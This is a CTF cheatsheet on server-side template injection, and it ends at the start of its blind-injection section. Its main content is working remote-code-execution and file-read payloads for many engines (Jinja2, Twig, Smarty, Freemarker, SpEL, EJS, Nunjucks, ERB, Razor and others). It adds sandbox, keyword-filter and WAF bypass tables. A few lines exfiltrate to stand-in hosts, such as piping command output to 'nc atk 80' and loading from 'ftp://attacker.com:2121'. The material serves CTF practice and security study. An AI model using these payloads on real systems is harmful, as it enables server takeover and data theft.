# SSTI — Hard CTF Web Cheatsheet

> Server-Side Template Injection. Goal in CTF: turn a `{{user_input}}` reflection into **RCE**, file-read, or SSRF.
> Most "hard" CTF SSTI challenges are *not* "find the bug" — the reflection is obvious. The hard part is **engine fingerprinting + sandbox/filter bypass**. Optimize for that.

---

## 0. The CTF mental model (read this first)

A modern SSTI challenge has 4 walls:

1. **Reflection wall** — does user input reach a template *render* call (not just string concat)?
2. **Engine wall** — *which* template engine? (Jinja2 vs Twig vs Freemarker vs Handlebars vs ...) — payloads do **not** port across engines.
3. **Filter wall** — keyword/char blacklist (`__`, `class`, `request`, `.`, `[`, `'`, space, etc.) or regex denylist.
4. **Sandbox wall** — engine ships with a SandboxedEnvironment (Jinja2), Secure Mode (Velocity), restricted globals (Twig sandbox), `noSafeEvalAllowed` (Pug), etc.

Hard CTF = walls 3+4 stacked. Easy CTF = wall 1 only. **Always fingerprint before throwing payloads.**

### What it looks like in a challenge

- Profile / bio / name / nickname field reflected in response **including a template-y context** (rendered HTML, error pages, PDF generation, mailers, "preview" pages).
- A `template=` / `page=` / `lang=` / `theme=` parameter.
- A "render this markdown / handlebars / jinja string" admin panel.
- A WAF that blocks XSS chars but not `{{` `${` `<%`.
- A bot/headless visitor that **renders an email template** built from your input.
- Errors mentioning `jinja2.exceptions`, `TemplateSyntaxError`, `freemarker.core`, `org.apache.velocity`, `Smarty`, `Twig_Error`, `EJS`, `Handlebars`, `Pug` → engine pre-fingerprinted for you.

### Identification signals (how to know it's an SSTI challenge / where to hit)

- `{{ }}` `{% %}` `${ }` `<%= %>` `#{ }` `#set` `*{ }` appear in challenge HTML, source, or stack traces.
- The same input behaves differently when wrapped vs not (`hi` echoes as `hi`, but `{{7*7}}` becomes `49`).
- Errors leak `TemplateSyntaxError`, `freemarker.core`, `velocity.runtime`, `Twig_Error`, `Smarty`, `EJS`, `Liquid::SyntaxError`, `ERB`.
- Source has `render_template_string`, `Template(...).render`, `Mustache.render`, `ejs.render`, `Handlebars.compile`, `eval` over user template.
- Sinks: error pages, email previews, PDF render, /admin/template, /admin/banner, markdown render, server-side rendering layer (Next.js getServerSideProps echoing into a template), GraphQL custom error formatters.
- WAF blocks XSS but allows curly braces.
- "Beta / preview / WYSIWYG" feature that "lets you customize" a template.

---

## 1. Detection — universal probes (always run these first)

Throw these in *every* reflected field. Order matters: cheapest → loudest.

### 1.1 The polyglot oracle

```
${{<%[%'"}}%\
```

Triggers an error in almost every engine. The error class tells you what's running. Used by SSTImap.

### 1.2 Math evaluation (the "49" test)

| Engine class             | Payload          | Output if vulnerable |
|--------------------------|------------------|----------------------|
| Jinja2 / Twig / Nunjucks | `{{7*7}}`        | `49`                 |
| Jinja2 / Twig (concat)   | `{{7*'7'}}`      | Jinja=`7777777`, Twig=`49` (distinguisher) |
| Mako / ERB / EJS         | `<%= 7*7 %>`     | `49`                 |
| Mako (alt)               | `${7*7}`         | `49`                 |
| Smarty                   | `{$smarty.version}` / `{7*7}` | version / `49` |
| Freemarker / Velocity / Thymeleaf / SpEL | `${7*7}` | `49` |
| Handlebars (no math by default — needs helper) | `{{#with "s" as \|string\|}}...` | shows helper exists |
| Pug                      | `#{7*7}`         | `49`                 |
| Razor                    | `@(7*7)`         | `49`                 |
| Tornado                  | `{{7*7}}`        | `49`                 |
| Go html/template         | `{{ . }}`        | dumps context        |

Send `{{7*7}}` *and* `${7*7}` *and* `<%= 7*7 %>` *and* `#{7*7}` in one request (in different fields if separate); the one that returns `49` narrows it instantly.

### 1.3 Distinguishers (when math test reduces to ≥2 candidates)

| Test                  | Jinja2          | Twig            | Nunjucks        | Freemarker      | Velocity        | Smarty          |
|-----------------------|-----------------|-----------------|-----------------|-----------------|-----------------|-----------------|
| `{{7*'7'}}`           | `7777777`       | `49`            | `7777777`       | n/a             | n/a             | n/a             |
| `${7*7}`              | literal         | literal         | literal         | `49`            | `49`            | literal         |
| `{{7*7}}`             | `49`            | `49`            | `49`            | literal         | literal         | `49`            |
| `{{self}}`            | `<TemplateRef>` | err             | err             | n/a             | n/a             | n/a             |
| `{{request}}`         | `<Request ...>` | err             | err             | n/a             | n/a             | n/a             |
| `{{_self}}`           | err             | `<Twig\Template>` | err           | n/a             | n/a             | n/a             |
| `<#assign x=1>`       | n/a             | n/a             | n/a             | works           | n/a             | n/a             |
| `#set($x=1)$x`        | n/a             | n/a             | n/a             | n/a             | `1`             | n/a             |
| `{$smarty.version}`   | n/a             | n/a             | n/a             | n/a             | n/a             | version string  |

### 1.4 Error-based fingerprint

Throw a *guaranteed* syntax error (`{{`, `{%`, `<%=`, `${`, `#{`, `@(`, `{!`) and read the stack trace class:

| Error class fragment              | Engine            |
|-----------------------------------|-------------------|
| `jinja2.exceptions.*`             | Jinja2            |
| `mako.exceptions`                 | Mako              |
| `tornado.template`                | Tornado           |
| `Twig\Error\*` / `Twig_Error_*`   | Twig              |
| `SmartyException` / `Smarty_Internal` | Smarty        |
| `freemarker.core.*`               | Freemarker        |
| `org.apache.velocity.*`           | Velocity          |
| `org.thymeleaf.exceptions.*`      | Thymeleaf         |
| `org.springframework.expression.*`| SpEL              |
| `groovy.lang.*`                   | Groovy            |
| `Handlebars: Parse error`         | Handlebars        |
| `EJS` / `at new Function (...)`   | EJS               |
| `Pug:` / `jade:`                  | Pug/Jade          |
| `Liquid::SyntaxError`             | Liquid            |
| `(erb):` / `ERB::`                | ERB               |
| `template: ... :unexpected`       | Go text/html template |

---

## 2. Engine fingerprint decision tree (run top-down)

```
Math test {{7*7}} returns 49 ?
├─ YES  → try {{7*'7'}}
│         ├─ "7777777"          → Jinja2 / Nunjucks
│         │     → {{self}} present → Jinja2  ;  err → Nunjucks
│         ├─ "49"               → Twig (or Smarty / Handlebars-with-math-helper)
│         │     → {$smarty.version} works → Smarty
│         │     → {{_self}} = <Twig\Template> → Twig
│         └─ literal/err
│               → likely Mako/Tornado/ERB/EJS — test  ${7*7}  and  <%= 7*7 %>
└─ NO   → try ${7*7}=49 ?
          ├─ YES → Freemarker / Velocity / Thymeleaf / SpEL / JSP-EL
          │        → <#assign x=1>${x}  works  → Freemarker
          │        → #set($x=7)$x       works  → Velocity
          │        → *{...}  / `__${expr}__` style in HTML attr → Thymeleaf
          │        → ${T(java.lang.Runtime)...}                → SpEL
          └─ NO  → try  #{7*7}=49  (Pug)  /  @(7*7)=49  (Razor)  / `{{ . }}` (Go)
                   if nothing → likely Handlebars (need helper); try {{#with "x" as |s|}}{{s.constructor}}{{/with}}
```

---

## 3. Per-engine deep dive

> Each engine block: 1) detect, 2) leak class/object hierarchy, 3) escalate to RCE/file-read/SSRF, 4) common filter bypass.

---

### 3.1 Jinja2 (Python — Flask, FastAPI, Ansible) ⭐⭐⭐

**Detect:** `{{7*7}}=49` AND `{{7*'7'}}=7777777` AND `{{self}}` exists.

**Object hierarchy:**

```jinja
{{ ''.__class__.__mro__ }}
{{ ''.__class__.__mro__[1].__subclasses__() }}     # full subclass list
```

Find a useful class index in `__subclasses__()` — these vary by Python version. Targets:

- `subprocess.Popen`
- `os._wrap_close` (has `__init__.__globals__` → `os.system`, `os.popen`)
- `<class 'warnings.catch_warnings'>` → `__init__.__globals__['__builtins__']`
- `<class '_frozen_importlib.BuiltinImporter'>`

**Classic RCE payloads:**

```jinja
{{ ''.__class__.__mro__[1].__subclasses__()[<IDX>]('id', shell=True, stdout=-1).communicate() }}
```

Universal version-agnostic chains (no need to find the index):

```jinja
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ joiner.__init__.__globals__.os.popen('id').read() }}
{{ namespace.__init__.__globals__.os.popen('id').read() }}
{{ lipsum.__globals__.os.popen('id').read() }}
{{ lipsum.__globals__['os'].popen('id').read() }}
{{ url_for.__globals__.os.popen('id').read() }}
{{ get_flashed_messages.__globals__.os.popen('id').read() }}
{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}
{{ config.from_envvar.__globals__.os.popen('id').read() }}
{{ ''.__class__.__base__.__subclasses__()[<n>].__init__.__globals__['os'].popen('id').read() }}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

**Read flag (no RCE, e.g. SandboxedEnvironment that blocks `os`):**

```jinja
{{ get_flashed_messages.__globals__.__builtins__.open("/flag").read() }}
{{ config['__class__']['__init__']['__globals__']['__builtins__']['open']('/flag').read() }}
```

**SandboxedEnvironment escape (Jinja2 ≤3.x):**

The sandbox blocks `__class__`, `__bases__`, `__subclasses__`, `__globals__` via attribute access. Bypass with **`|attr()`** filter or item access:

```jinja
{{ ''['__class__'] }}                         # __getitem__ bypass
{{ ''|attr('__class__') }}                    # filter bypass
{{ request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f') }}   # \x escapes in attr name
{{ request|attr(["__cl","ass__"]|join) }}     # join bypass for keyword filters
{{ (lipsum|attr('__globals__')).os.popen('id').read() }}
```

**Filter-bypass arsenal (Jinja2):**

| Blocked              | Bypass                                                                 |
|----------------------|------------------------------------------------------------------------|
| `__` / `_`           | `\x5f\x5f`, hex escapes inside string; `|attr()` with hex; `request['args']['x']` to pull underscore-string from query |
| `class`              | `['cla'+'ss']`, `['cl'~'ass']`, `request['args']['cls']` with `?cls=__class__` |
| `.`                  | `['attr']` everywhere; `|attr('attr')`                                 |
| `[` `]`              | `|attr('x')|attr('y')` chain; `.__getitem__('x')` via `|attr`          |
| `'` `"`              | `dict(__cl=a,ass__=b)|join` to build strings without quotes            |
| `request`            | `lipsum`, `cycler`, `joiner`, `namespace`, `url_for`, `config`, `g`, `session` |
| `os`                 | `__import__('os')` / `__builtins__.__import__('os')` / `subprocess`     |
| `popen` / `system`   | `subprocess.check_output(['id'])` / `eval("__import__('os').system('id')")` |
| `{{` `}}`            | `{% set x = ... %}` + `{% print x %}`; or use `{%- %}`                  |
| `{%`                 | `{%set` (`set` is a keyword — sometimes only blocked with space)        |
| length checks        | `{{ ()|select|string|first|count }}` short chains                       |
| no spaces            | use `~`/`+` for concat; tabs `\t`; newlines `\n`; comments `{# #}`      |

**No-quote string trick (very common in hard CTF):**

```jinja
{{ dict(__cla=1,ss__=2)|join }}              → "__class__"  (join the keys)
{{ ()|select|string|first }}                 → "<"
{{ (lipsum|attr(((),)|select|string|first ... )) }}  # long but works
```

**No-bracket no-dot trick (only `|`, `~`, function calls allowed):**

```jinja
{{ lipsum|attr('__globals__'|string)|attr('get')('os')|attr('popen')('id')|attr('read')() }}
```

**Reading the flag when output is HTML-escaped / no quotes / no underscore — `request.args` smuggling:**

```
?cmd=__class__&p=__globals__&o=os&c=popen
{{ ''[request.args.cmd][request.args.p][request.args.o].popen(request.args.cmd2)... }}
```

**Blind Jinja2 — see §6.**

---

### 3.2 Twig (PHP — Symfony, Drupal 8+, Craft CMS) ⭐⭐

**Detect:** `{{7*7}}=49`, `{{7*'7'}}=49`, `{{_self}}` shows `Twig\Template` or empty.

**RCE (Twig <2.x, classic):**

```twig
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}
{{_self.env.setCache("ftp://attacker.com:2121")}}{{_self.env.loadTemplate("backdoor")}}
```

**Twig ≥1.20 sandbox / modern (no `_self.env`):**

```twig
{{['id']|filter('system')}}
{{['id']|filter('passthru')}}
{{['id']|map('system')|join}}
{{['cat /flag']|map('system')|join}}
{{["id"]|reduce("system")}}
{{['/etc/passwd']|map('file_get_contents')|join}}
```

**Sort/sort-callback (works in sandboxed Twig in older Symfony):**

```twig
{{['id','id']|sort('system')|join(',')}}
```

**Drupal-flavoured filter chains:**

```twig
{{ ['id']|filter('passthru') }}
{{ ['<?php system($_GET[0]);'] |  ... }}  // when file_put_contents reachable via service
```

**Sandbox internals (when `SecurityPolicy` denies dangerous tags):**

- Whitelisted filter `format`: `{{"%s"|format(7*7)}}`
- Whitelisted filter `replace`: stage strings without quotes.
- `attribute()` function for dynamic property access — often allowed:

```twig
{{ attribute(_self, 'env') }}
{{ attribute(_self.env, 'getFilter', ['system']) }}
```

**Symfony `app.*` globals (when reachable):**

```twig
{{ app.request.server.get('SCRIPT_FILENAME') }}
{{ app.session.all() }}
{{ dump(_context) }}
```

**Filter bypass:**

| Blocked         | Bypass                                          |
|-----------------|-------------------------------------------------|
| `system`        | `passthru`, `exec`, `shell_exec`, `proc_open`, `popen` |
| `_self.env`     | `_context._self.env`, attribute chain via `attribute()` |
| `{{`            | `{%- %}` block tags                              |
| keyword filter  | concat via `~`: `{{"sys"~"tem"}}`                |

---

### 3.3 Smarty (PHP — older sites, ImpressCMS, XOOPS) ⭐

**Detect:** `{$smarty.version}` prints version. `{7*7}` → `49`.

**RCE — old Smarty (<3):**

```smarty
{php}system('id');{/php}
```

**RCE — Smarty 3+ (sandboxed):**

```smarty
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php system($_GET['c']);?>",self::clearConfig())}
{system('id')}                                 # if PHP funcs allowed
{$smarty.template_object->smarty->_get_filter}
{function name=rce}{system('id')}{/function}{rce}
{if phpinfo()}{/if}                            # when {if} evals PHP-ish expressions
{math equation="id" func="system"}
```

**Modern Smarty 3.1.30+ disables direct PHP, but `{if}` may still call functions:**

```smarty
{if system('id')}1{/if}
{if readfile('/flag')}1{/if}
{Smarty_Internal_Debug::display_debug($_SERVER)}
```

---

### 3.4 Mako (Python — Pylons, older Pyramid) ⭐

**Detect:** `${7*7}=49`, error `mako.exceptions`.

**RCE:**

```mako
<%
import os
x=os.popen('id').read()
%>
${x}

${self.module.cache.util.os.system('id')}
${"".__class__.__mro__[1].__subclasses__()[<n>](...)}
${__import__('os').popen('id').read()}
<% __import__('os').system('id') %>
```

---

### 3.5 Tornado (Python) ⭐

**Detect:** `{{7*7}}=49`, no `self.__init__` chain like Jinja2 (different model).

**RCE:**

```
{% import os %}{{os.popen('id').read()}}
{% import subprocess %}{{subprocess.check_output(['id'])}}
{% raw os.popen('id').read() %}
```

---

### 3.6 Django Templates (limited — usually NOT RCE) ⚠️

Django template language is intentionally restricted. Almost never RCE.

**What you CAN do:** info leak via `{{ settings.SECRET_KEY }}` (if a `settings` context var leaks in), `{% debug %}`, `{{ user|attr:"is_superuser" }}` — chase **misconfigured custom tags** or `debug=True` `Werkzeug`-style consoles.

**RCE only via:** custom unsafe tag, or `mark_safe`/`format_html` user-controlled, or chained with pickle in session.

---

### 3.7 Freemarker (Java — Liferay, Confluence, Spring, Alfresco) ⭐⭐⭐

**Detect:** `${7*7}=49`, `<#assign x=1>${x}` works, errors `freemarker.core`.

**RCE — classic `Execute` builtin:**

```freemarker
<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }
<#assign value="freemarker.template.utility.Execute"?new()>${value("cat /flag")}
```

**RCE — `ObjectConstructor` (when above blocked):**

```freemarker
<#assign classloader=object?api.class.protectionDomain.classLoader>
<#assign owc="freemarker.template.utility.ObjectConstructor"?new()>
${owc("java.lang.ProcessBuilder",["id"]).start()}
```

**RCE — `JythonRuntime` (when present):**

```freemarker
<#assign value="freemarker.template.utility.JythonRuntime"?new()>
<@value>import os;os.system("id")</@value>
```

**Freemarker 2.3.30+ — `?api` / `?new` may be disabled:**

```freemarker
${"".getClass().forName("java.lang.Runtime").getMethods()[6].invoke("".getClass().forName("java.lang.Runtime").getMethods()[7].invoke(null),"id")}
```

**Sandbox/`new_builtin_class_resolver` restricted — bypass via `?eval`:**

```freemarker
${"freemarker.template.utility.Execute"?eval}    # may bypass class allowlist
```

---

### 3.8 Velocity (Java — older Apache stack, VTL templates) ⭐⭐

**Detect:** `#set($x=7*7)$x` → `49`. `${7*7}` may also work.

**RCE:**

```velocity
#set($e="exp")
#set($a=$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("id"))
$a.waitFor()
$a.getInputStream()

## one-liner reflection
$class.inspect("java.lang.Runtime").type.getRuntime().exec("id")
```

**Velocity Tools (when `$context` style available):**

```velocity
#set($x=$context.getClass().forName("java.lang.Runtime").getRuntime().exec("id"))
```

---

### 3.9 Thymeleaf (Java — Spring) ⭐⭐

**Detect:** `${...}` inside an `th:*` attribute, `*{...}` selection vars.

**RCE — `__${...}__::.x` inline expression (the only practical SSTI in Thymeleaf):**

```
http://t/path?lang=__${T(java.lang.Runtime).getRuntime().exec("id")}__::.x
http://t/path?x=__${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec("id").getInputStream()).next()}__::.x
```

Needs a controller that returns `"page/" + userInput`-style view name → resolved by `ThymeleafView` → expression eval. *Thymeleaf SSTI is essentially SpEL RCE in disguise.*

---

### 3.10 Spring SpEL (Java) ⭐⭐⭐

**Detect:** any `${...}` evaluated by `StandardEvaluationContext` (search source for `SpelExpressionParser`).

**RCE:**

```
${T(java.lang.Runtime).getRuntime().exec("id")}
${T(java.lang.Runtime).getRuntime().exec(new String[]{"sh","-c","id|nc atk 80"})}
${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec("id").getInputStream())}
${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec("id").getInputStream()).next()}
```

**SimpleEvaluationContext (restricted) — much harder, often only property access. Try:**

```
${@runtimeBean.exec("id")}      # if a bean is exposed
${systemProperties['user.dir']}
```

---

### 3.11 Pebble (Java) ⭐

**Detect:** `{{7*7}}=49`, `pebble` in error.

**RCE:**

```
{{ 'a'.getClass().forName('java.lang.Runtime').getRuntime().exec('id') }}
{{ {}.constructor.getClass().forName(...) }}
{% set cmd='id' %}{{ cmd.getClass().forName('java.lang.Runtime')... }}
```

---

### 3.12 JinJava (Java/HubSpot) ⭐

Jinja-syntax, Java backend.

```
{{'a'.getClass().forName('javax.script.ScriptEngineManager').newInstance().getEngineByName('js').eval('java.lang.Runtime.getRuntime().exec("id")')}}
```

---

### 3.13 Groovy templates (Java/SimpleTemplateEngine/StreamingTemplate) ⭐

```
${"id".execute().text}
<% out.println("id".execute().text) %>
${new ProcessBuilder(["id"]).start().text}
```

---

### 3.14 Handlebars / Mustache (Node) ⭐⭐⭐

**Detect:** `{{ }}`, but `{{7*7}}` prints literal (no math). Try a helper-existence probe:

```handlebars
{{#with "s" as |string|}}{{/with}}
```

**Classic RCE — pre-4.5.0 Handlebars (prototype-pollution-style escape):**

```handlebars
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').execSync('id');"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

**Modern Handlebars (≥4.5.0) blocks above. Look for:**

- Custom helpers (`eval`, `js`, `exec`) — challenge-specific.
- Use as a **server-side template that lets you embed Mustache partials referring to file paths** — chains to LFI.
- `lookup` + prototype-pollution-controlled `__proto__` — only when paired with another bug.

---

### 3.15 EJS (Node) ⭐⭐⭐

**Detect:** `<%= 7*7 %>=49`, scriptlet `<% ... %>` works, error mentions `ejs`.

**RCE — scriptlet (when full `<% %>` allowed):**

```ejs
<% global.process.mainModule.require('child_process').exec('id') %>
<%= global.process.mainModule.require('child_process').execSync('id') %>
<%- include('/etc/passwd') %>
```

**RCE — when only `<%= %>` (output) is allowed, EJS *outputDelimiter* trick (pre-3.x):**

```
?settings[view options][outputFunctionName]=x;return process.mainModule.require('child_process').execSync('id')//
```

**RCE — EJS prototype-pollution + `escapeFunction` (with `__proto__`-style param):**

```
{"__proto__":{"client":"1","escapeFunction":"1; return process.mainModule.require('child_process').execSync('id')"}}
```

**RCE — `include` with absolute path (file disclosure):**

```ejs
<%- include('/etc/passwd') %>
<%- include('../../../../etc/passwd') %>
```

---

### 3.16 Pug / Jade (Node) ⭐⭐

**Detect:** `#{7*7}=49`, indentation-sensitive errors.

**RCE — when `pretty:true` / no sandbox:**

```pug
- var x = global.process.mainModule.require('child_process').execSync('id')
=x
```

**Inline:**

```
#{global.process.mainModule.require('child_process').execSync('id').toString()}
```

**With `pug.compile` + `compileDebug:false` + `cache`, often need to escape via `!{...}`:**

```pug
!{ global.process.mainModule.require('child_process').execSync('id') }
```

---

### 3.17 Nunjucks (Node) ⭐⭐⭐

**Detect:** `{{7*7}}=49` and `{{7*'7'}}=7777777` (Jinja-like) **but** running in Node (Express usually). `{{self}}` errors.

**RCE:**

```nunjucks
{{ range.constructor("return global.process.mainModule.require('child_process').execSync('id')")() }}
{{ ''.constructor.constructor("return process")().mainModule.require('child_process').execSync('id') }}
{{ joiner.constructor("return process")() ... }}
{{ cycler.constructor(...) }}
```

**Sandbox bypass (Nunjucks autoescape):**

```nunjucks
{{ range.constructor("return (function(){var p=this.process||global.process;return p.mainModule.require('child_process').execSync('id').toString()})()", "")() }}
```

---

### 3.18 doT / Mustache / Marko / Hogan / LiquidJS / Underscore ⭐

| Engine    | Probe              | RCE pattern                                                |
|-----------|--------------------|------------------------------------------------------------|
| doT       | `{{=7*7}}`         | `{{=process.mainModule.require('child_process').execSync('id')}}` |
| Marko     | `${7*7}` in `.marko` | `${ require('child_process').execSync('id') }`            |
| LiquidJS  | `{{ 7 | times: 7 }}` | no eval; chase custom filter / file read with `include`   |
| Underscore| `<%= 7*7 %>`       | `<%= process.mainModule.require('child_process').execSync('id') %>` |
| Hogan     | `{{ }}`            | logic-less, no RCE alone — chain                            |
| Mustache  | `{{ }}`            | logic-less; chase partials path traversal `{{> /etc/passwd}}` |

---

### 3.19 ERB (Ruby — Rails, Sinatra) ⭐⭐

**Detect:** `<%= 7*7 %>=49`, error mentions `(erb):`.

**RCE:**

```erb
<%= `id` %>
<%= IO.popen('id').read %>
<%= system("id") %>
<%= Kernel.exec('id') %>
<%= File.read('/flag') %>
<% require 'open3'; out,_=Open3.capture2('id') %><%= out %>
<%= eval(params[:p]) %>
```

**Output-only mode `<%= %>` allowed but not `<% %>`:**

```erb
<%= `id` %>
<%= File.open('/flag').read %>
```

---

### 3.20 Slim / Haml (Ruby) ⭐

**Slim:**

```slim
- system('id')
== `id`
```

**Haml:**

```haml
- system('id')
= `id`
```

---

### 3.21 Liquid (Ruby — Shopify, Jekyll) — usually safe ⚠️

Liquid is intentionally non-Turing-complete. Rare RCE *unless*:

- A custom filter calls `eval`.
- `assign` allows `class` introspection (it doesn't, by default).
- Includes with user-controlled path → file read.

```liquid
{% include settings.user_template %}
{% raw %}{{ }}{% endraw %}     # debugging
```

---

### 3.22 Razor (.NET) ⭐⭐

**Detect:** `@(7*7)=49`.

**RCE:**

```razor
@(System.Diagnostics.Process.Start("cmd.exe","/c id"))
@System.IO.File.ReadAllText("c:/flag.txt")
@{var p = new System.Diagnostics.Process(); p.StartInfo.FileName="cmd"; p.StartInfo.Arguments="/c id"; p.StartInfo.RedirectStandardOutput=true; p.StartInfo.UseShellExecute=false; p.Start(); var s = p.StandardOutput.ReadToEnd();}@s
```

---

### 3.23 Go `text/template` / `html/template` ⭐

Detect: `{{ . }}` dumps the context.

**Rarely RCE** — no eval. But:

- Dump entire context → leak secrets, JWT keys, env: `{{ . }}` `{{ printf "%#v" . }}`.
- Access methods on `.` — challenge-specific exposed methods (`.Exec`, `.Run`, `.Shell`) → instant RCE.
- Go templates can call any exposed func — read source for `FuncMap` registrations.

```
{{call .Exec "id"}}
{{.User.Password}}
{{printf "%+v" .}}
```

---

### 3.24 Mustache partials path traversal ⚠️

Any `Mustache`-family `{{> partialName}}` whose name is user-controlled → arbitrary file read:

```
{{> /etc/passwd}}
{{> ../../../../etc/passwd}}
```

---

## 4. Bypass techniques (the hard CTF meat)

### 4.1 Keyword blacklists

| Blocked keyword       | Bypass                                                                   |
|-----------------------|--------------------------------------------------------------------------|
| `__class__`           | `["__cl"+"ass__"]`, `\x5f\x5fclass\x5f\x5f`, `["__cla"~"ss__"]`, `|attr('__class__')` |
| `system`              | `sy"+"stem`, `sy\x73tem` if engine decodes, `passthru`, `exec`, `popen`, `proc_open`, `eval('system')` |
| `popen` `os` `subprocess` | `__import__`+`importlib`; `getattr(builtins,'__import__')('os')`; use `socket`/`platform`/`pty` |
| `request`             | `lipsum`, `cycler`, `joiner`, `namespace`, `url_for`, `config`, `g`, `session`, `application` |
| `flag`                | `fla`+`g`, `f\x6cag`, `chr(102)+chr(108)+chr(97)+chr(103)`, list join     |
| `/flag` path filter   | `/proc/self/root/flag`, `/./flag`, double slash, glob `/fl?g`, `${PWD}/flag` via shell |
| `import`              | `__getattribute__('__imp'+'ort__')`                                       |
| `eval`                | `compile`+`exec`, `__builtins__['ev'+'al']`                               |

### 4.2 Character blacklists

| Blocked     | Bypass                                                                  |
|-------------|-------------------------------------------------------------------------|
| `.` (dot)   | `[...]`, `|attr(...)`, `getattr(o,'x')`                                  |
| `[` `]`     | `|attr('x')` chain; `(getattr)(o,'x')`                                   |
| `'` `"`     | Build strings: `dict(__cl=0,ass__=0)|join`, `request.args.x`, `()|select|string` shards |
| `_`         | `request.args.x` smuggling, hex `\x5f`, `chr(95)`                        |
| `\` `/`     | Encode in payload generation step; or use `os.sep` after access          |
| space       | `\t`, `\n`, `+`, `{# #}` comments, no-space `not()` style                |
| `{` `}`     | URL encode `%7B`, double encode, use `{%set%}` instead of `{{}}`         |
| `(` `)`     | Some engines accept method refs without invocation; or call via filter `|f` |
| `;`         | newlines, separate statements                                            |
| `>` `<`     | Avoid HTML-escape — most engines emit pre-escaped output anyway          |

### 4.3 Length limits

- Save state in `{% set x = ... %}` first request, reuse in second (when engine caches or session-context persists — rare).
- Use Jinja2 `request.args.x` smuggling — keep template tiny, push code to query string.
- Compress with chr/ord helpers.

### 4.4 Engine-specific sandbox escapes

**Jinja2 `SandboxedEnvironment`:**
- Blocks `__getattr__` on `_` prefixed attrs → use `|attr()` or `__getitem__`.
- Blocks `mro`/`subclasses` traversal → use globals shortcut (`lipsum.__globals__`).
- Even `ImmutableSandboxedEnvironment` falls to globals chain. Try every callable in `request.environ` `g` `session` `config` for `__globals__`.

**Twig `SecurityPolicy`:**
- Allowlists tags/filters/methods. Look for callable filters that take a callback: `filter`, `map`, `sort`, `reduce`. Any of them = RCE if `system`/`passthru` reachable.

**Velocity SecureUberspector / SecureIntrospector:**
- Blocks `getClass`. Bypass via `$class.inspect(...)` if `ClassTool` is in context (older VelocityTools), or `$context.get('class')`.

**Freemarker — `unsafe_methods` denylist (Confluence-style):**
- `?eval`, `?new` on `freemarker.template.utility.Execute` blocked. Try `?api`, `?api.class`, or reach `protectionDomain` to walk to `ClassLoader.loadClass("java.lang.Runtime")`.

**Nunjucks `autoescape:true`:**
- Output is HTML-escaped but **evaluation still happens**. Use OOB exfil — see §6.

### 4.5 WAF bypasses (in front of the template)

- **Comment splitting**: Jinja `{# #}`, Twig `{# #}` between every char to defeat regex.
- **Unicode normalization**: `｛｛` (fullwidth) → server may normalize to `{{`. Try `{{`.
- **Double encoding**: `%257b%257b` if upstream decodes twice.
- **Chunked transfer + small chunks** to evade content-length-based WAF rules.
- **HTTP/2 / pipelining** desync to deliver payload past a request-line WAF (rare in CTF).
- **Mixed engine fields**: send payload split across two fields the app concatenates.

### 4.6 No-output / output-stripped contexts

- Template runs but output goes to a log → use OOB (§6) or *side-effects* (file write, env mutation, cache poison).
- Output truncated to N chars → reflect into a *separate* attacker-controlled storage (DB write via `{% set %}` if app persists).
- Output HTML-escaped → use OOB; or write to disk (`open('/tmp/x','w').write(...)` then read via a separate file-read endpoint).

---

## 5. Cross-engine RCE primitives table

When you've fingerprinted the engine, jump straight here.

| Engine        | Shortest RCE payload                                                                      |
|---------------|-------------------------------------------------------------------------------------------|
| Jinja2        | `{{cycler.__init__.__globals__.os.popen('id').read()}}`                                  |
| Jinja2 (sandbox) | `{{lipsum\|attr('__globals__')\|attr('get')('os')\|attr('popen')('id')\|attr('read')()}}` |
| Twig (≤1.x)   | `{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}`    |
| Twig (modern) | `{{['id']\|filter('system')}}`                                                            |
| Smarty (<3)   | `{php}system('id');{/php}`                                                                |
| Smarty (3+)   | `{if system('id')}1{/if}`                                                                 |
| Mako          | `<% __import__('os').system('id') %>`                                                     |
| Tornado       | `{% import os %}{{os.popen('id').read()}}`                                                |
| Freemarker    | `<#assign x="freemarker.template.utility.Execute"?new()>${x("id")}`                       |
| Velocity      | `#set($x=$class.inspect("java.lang.Runtime").type.getRuntime().exec("id"))$x.waitFor()`  |
| Thymeleaf     | `__${T(java.lang.Runtime).getRuntime().exec("id")}__::.x`                                |
| SpEL          | `${T(java.lang.Runtime).getRuntime().exec("id")}`                                        |
| Pebble        | `{{'a'.getClass().forName('java.lang.Runtime').getRuntime().exec('id')}}`                 |
| Groovy        | `${"id".execute().text}`                                                                  |
| Handlebars(<4.5)| (long prototype-walk payload — §3.14)                                                  |
| EJS           | `<%- global.process.mainModule.require('child_process').execSync('id') %>`               |
| Pug           | `#{global.process.mainModule.require('child_process').execSync('id')}`                   |
| Nunjucks      | `{{range.constructor("return process.mainModule.require('child_process').execSync('id')")()}}` |
| doT           | `{{=process.mainModule.require('child_process').execSync('id')}}`                        |
| Marko/Underscore | `<%= require('child_process').execSync('id') %>`                                       |
| ERB           | `<%= \`id\` %>`                                                                           |
| Slim          | `== \`id\``                                                                               |
| Razor         | `@System.Diagnostics.Process.Start("cmd","/c id")`                                       |
| Go template   | `{{call .Shell "id"}}` (only if `Shell` exposed)                                          |

---

## 6. Blind SSTI (no output reflection)

Order of preference: **DNS > HTTP OOB > Time > Error-content-length**.

